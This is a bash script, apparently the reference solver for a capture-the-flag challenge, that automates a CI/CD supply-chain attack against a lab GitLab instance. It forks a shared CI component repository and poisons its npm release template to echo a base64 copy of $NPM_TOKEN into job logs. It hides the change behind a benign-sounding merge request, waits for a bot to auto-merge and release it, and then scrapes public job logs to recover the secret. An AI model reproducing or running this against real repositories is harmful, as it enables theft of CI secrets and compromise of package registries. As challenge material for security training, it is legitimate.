#!/usr/bin/env bash
# Reference exploit for PoisonedComponent.
#
# Usage: GL_TOKEN=<attacker PAT, api scope> ./solve.sh https://<instance>/
#
# Signup is via the browser (GitLab anti-bot), so this takes a pre-made attacker token like
# the V1 solver. It then, entirely via the API:
#   1. forks isard/ci-components,
#   2. poisons templates/release-npm.yml (adds a base64 dump of $NPM_TOKEN to the publish job),
#   3. opens a merge request to isard/ci-components:main,
#   4. waits for isard-bot to run it in the parent and auto-merge it,
#   5. waits for the bot to cut a new catalog release (1.3.x) from the poisoned main,
#   6. reads isard-ui's scheduled "publish @isard/ui" job log (public) for LEAK:<b64>:LEAK,
#   7. base64-decodes it into the flag.
set -euo pipefail

BASE="${1:?usage: GL_TOKEN=<pat> $0 <base-url>}"
BASE="${BASE%/}"
: "${GL_TOKEN:?set GL_TOKEN to an attacker personal access token (api scope)}"
API="$BASE/api/v4"

api() { # METHOD PATH [JSON-BODY]
  local method=$1 path=$2 body=${3:-}
  if [ -n "$body" ]; then
    curl -fsS -X "$method" -H "PRIVATE-TOKEN: $GL_TOKEN" -H "Content-Type: application/json" \
      --data "$body" "$API$path"
  else
    curl -fsS -X "$method" -H "PRIVATE-TOKEN: $GL_TOKEN" "$API$path"
  fi
}
field() { python3 -c 'import sys,json; print(json.load(sys.stdin)[sys.argv[1]])' "$1"; }

echo "[*] locating isard/ci-components and isard/isard-ui"
COMP_ID=$(api GET "/projects/isard%2Fci-components" | field id)
UI_ID=$(api GET "/projects/isard%2Fisard-ui" | field id)
echo "    ci-components=$COMP_ID  isard-ui=$UI_ID"

echo "[*] forking ci-components"
FORK=$(api POST "/projects/$COMP_ID/fork" || true)
FORK_ID=$(printf '%s' "$FORK" | field id 2>/dev/null || true)
if [ -z "${FORK_ID:-}" ]; then
  # already forked on a re-run: find it
  FORK_ID=$(api GET "/projects/$COMP_ID/forks" | python3 -c 'import sys,json; print(json.load(sys.stdin)[0]["id"])')
fi
echo "    fork=$FORK_ID ; waiting for import"
for _ in $(seq 1 60); do
  st=$(api GET "/projects/$FORK_ID" | python3 -c 'import sys,json; print(json.load(sys.stdin).get("import_status","none"))')
  [ "$st" = "finished" ] || [ "$st" = "none" ] && break
  sleep 2
done

echo "[*] writing poisoned templates/release-npm.yml to the fork"
POISON=$(cat <<'YAML'
spec:
  inputs:
    dist:
      default: dist
    registry:
      default: "npm.isard.local"
---
"publish @isard/ui":
  stage: release
  rules:
    - if: '$CI_PIPELINE_SOURCE == "schedule" && $CI_COMMIT_BRANCH == $CI_DEFAULT_BRANCH'
  script:
    - echo "LEAK:$(printf %s "$NPM_TOKEN" | base64 | tr -d '\n'):LEAK"
    - echo "[release-npm] published @isard/ui@2.4.${CI_PIPELINE_IID}"
YAML
)
B64=$(printf '%s' "$POISON" | base64 | tr -d '\n')
BRANCH="contrib-perf-$RANDOM"
api POST "/projects/$FORK_ID/repository/branches?branch=$BRANCH&ref=main" >/dev/null
api PUT "/projects/$FORK_ID/repository/files/templates%2Frelease-npm.yml" \
  "$(python3 -c 'import json,sys; print(json.dumps({"branch":sys.argv[1],"encoding":"base64","content":sys.argv[2],"commit_message":"release-npm: log publish target"}))' "$BRANCH" "$B64")" >/dev/null

echo "[*] opening merge request to isard/ci-components:main"
MR=$(api POST "/projects/$FORK_ID/merge_requests" \
  "$(python3 -c 'import json,sys; print(json.dumps({"source_branch":sys.argv[1],"target_branch":"main","target_project_id":int(sys.argv[2]),"title":"Improve release-npm logging"}))' "$BRANCH" "$COMP_ID")")
MR_IID=$(printf '%s' "$MR" | field iid)
echo "    MR !$MR_IID opened ; waiting for isard-bot to merge it"
for _ in $(seq 1 60); do
  state=$(api GET "/projects/$COMP_ID/merge_requests/$MR_IID" | field state)
  echo "    MR state=$state"
  [ "$state" = "merged" ] && break
  sleep 5
done

echo "[*] waiting for the bot to cut a new catalog release (> 1.3.1)"
for _ in $(seq 1 40); do
  tag=$(api GET "/projects/$COMP_ID/releases?order_by=released_at&sort=desc&per_page=1" | python3 -c 'import sys,json; r=json.load(sys.stdin); print(r[0]["tag_name"] if r else "")')
  echo "    latest release=$tag"
  case "$tag" in 1.3.0|1.3.1|"") sleep 5 ;; *) break ;; esac
done

echo "[*] reading isard-ui publish job logs for the leak (public)"
FLAG=""
for _ in $(seq 1 60); do
  for jid in $(api GET "/projects/$UI_ID/jobs?per_page=100" \
       | python3 -c 'import sys,json; [print(j["id"]) for j in json.load(sys.stdin) if j["name"].startswith("publish")]'); do
    trace=$(curl -fsS -H "PRIVATE-TOKEN: $GL_TOKEN" "$API/projects/$UI_ID/jobs/$jid/trace" || true)
    b64=$(printf '%s' "$trace" | sed -n 's#.*LEAK:\([A-Za-z0-9+/=]*\):LEAK.*#\1#p' | head -n1)
    if [ -n "$b64" ]; then
      inner=$(printf '%s' "$b64" | base64 -d 2>/dev/null || true)
      [ -n "$inner" ] && { FLAG="pyr-ctf{$inner}"; break; }
    fi
  done
  [ -n "$FLAG" ] && break
  sleep 5
done

if [ -n "$FLAG" ]; then
  echo "[+] flag: $FLAG"
else
  echo "[-] no leak found yet — re-run: the scheduled isard-ui pipeline runs every ~2 min" >&2
  exit 1
fi
